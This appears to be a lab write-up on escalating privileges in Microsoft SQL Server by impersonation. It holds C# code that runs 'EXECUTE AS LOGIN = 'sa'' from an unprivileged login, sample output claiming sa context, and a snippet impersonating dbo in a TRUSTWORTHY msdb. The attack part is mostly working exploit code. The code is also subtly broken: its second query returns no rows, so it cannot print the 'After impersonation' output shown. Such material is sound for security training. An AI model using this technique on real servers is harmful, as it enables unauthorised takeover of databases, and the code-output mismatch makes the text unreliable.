# Try if can Impersonate the sa Login

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Data.SqlClient;

namespace SQLPE
{
    internal class Program
    {   
        static void Main(string[] args)
        {   
            string sqlServer = "mssqlsrv.xdrlab.local";
            string database = "master";
            string conString = "Server = " + sqlServer + "; Database = " + database + "; Integrated Security = True;";
            SqlConnection con = new SqlConnection(conString);

            try 
            {   
                con.Open();
                Console.WriteLine("Auth success!");
            }   
            catch
            {   
                Console.WriteLine("Auth failed!");
                Environment.Exit(0);
            }   
    
            // String query = "SELECT distinct b.name FROM sys.server_permissions a INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id WHERE a.permission_name = 'IMPERSONATE';";

            String query = "SELECT SYSTEM_USER;";
            SqlCommand command = new SqlCommand(query, con);
            SqlDataReader reader = command.ExecuteReader();
            while(reader.Read() == true)
            {   
                Console.WriteLine("Before impersonation");
                Console.WriteLine("Executing in the context of: " + reader[0]);
            }   
            reader.Close();

            String executeas = "EXECUTE AS LOGIN = 'sa';";
            command = new SqlCommand(executeas, con);
            reader = command.ExecuteReader();
            while(reader.Read() == true)
            {   
                Console.WriteLine("After impersonation");
                Console.WriteLine("Executing in the context of: " + reader[0]);
            }
            reader.Close();

            con.Close();
        }
    }
}
```

```powershell
PS C:\Tools> SQLPE.exe
Auth success!
Before impersonation
Executing in the context of: xdrlab\jieliau
After impersonation
Executing in the context of: sa
```

If we see above output, it means our unprivileged login (xdrlab\jieliau) can impersonate the _sa_ login.

The below is to demonstrate that the _guest_ user has been given permissions to impersonate _dbo_ in _msdb_ which has **TRUSTWORTHY** property enabled

```csharp
String executeas = "use msdb; EXECUTE AS USER = 'dbo';";
command = new SqlCommand(executeas, con);
reader = command.ExecuteReader();
```
